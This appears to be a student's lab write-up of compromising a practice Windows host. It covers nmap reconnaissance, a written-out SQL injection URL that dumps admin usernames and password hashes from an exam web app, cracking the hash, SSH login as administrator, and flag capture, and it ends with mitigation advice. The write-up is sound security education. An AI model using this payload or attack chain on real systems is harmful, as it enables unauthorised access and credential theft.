### Target IP Address
* `nslookup gloin.shire.org 10.0.5.22`

![image](https://github.com/user-attachments/assets/1681a7f0-c46b-400f-bb3a-ee0df198b693)

###  Open Ports
* `nmap -sV gloin.shire.org 10.0.5.31`

![image](https://github.com/user-attachments/assets/a64c228e-37d0-4a3c-87ef-864cfa09cac2)

### Discovered Vulnerability
* Using google chrome, you're able to go to 10.0.5.31 (It shows up an unsecure page, and then redirects you to this page)

![image](https://github.com/user-attachments/assets/0678cc22-b65c-4536-a898-f523bb8f8666)

### How you achieved a foothold
* Doing research and using searchsploit, I was able to find out about this exploit from this website: https://www.exploit-db.com/exploits/50398
* To get a foothold, I used this command: `http://127.0.0.1/entrance_exam/take_exam.php?id=%27+UNION+SELECT+1,username||%27;%27||password,3,4,5,6,7+FROM+admin_list;`

![image](https://github.com/user-attachments/assets/a996f483-e367-4b8e-b4a8-0dc96bc43625)

###  How you achieved root/Administrative level compromise
* With the screenshot above, I took that hash value, copy pasted it into crackstation. As I thought it'd be more efficient and less troublesome than using hashcat or JTR. 

![image](https://github.com/user-attachments/assets/653db5db-294b-4da7-8a72-83aebe69e894)

* From the scan earlier, I know this a windows system. So I SSH'ed into the Windows default admin account using the cracked hash password from above. 
* `ssh administrator@10.0.5.31`

![image](https://github.com/user-attachments/assets/bfef8f1f-f115-4a7e-9835-619002324e5f)

### User Flag
* `cat .\user-flag.txt`

![image](https://github.com/user-attachments/assets/56681f39-b106-4a68-adcf-98293d482fef)
###  Root Flag
* `cat .\root-flag.txt`

![image](https://github.com/user-attachments/assets/14ef7500-632e-46cc-ab50-9912d478b539)

###   How might the vulnerabilities be mitigated by the systems administrator and developer?
* Getting rid of default administrators account, as that is how I got access to this information. Granted, I do not have as much knowledge as actual malicious attackers, when they identify what OS you're using, they'll know of ways to get into those systems. It is always good to change credentials for any account, whether that be an account with privileges or just a user account. Having a secure and hard to crack credentials is a must. And if you're going to host a website of some sort, having a secure webpage is always needed as well. Because of the weak/vulnerable web page, I was able to use SQL injection to find information that was probably not meant to be found.  

## Reflection
* This target wasn't too much trouble once I knew what to do and where to look. The only trouble at first, was figuring out what the website meant, and once I did research, it was easy. As I realized it was an SQL injection, meaning if I used what I did previously for the class activity, I could navigate my way around the webpage using SQL injections. Which is this website (https://www.exploit-db.com/exploits/50398) provided me with all the information I needed. 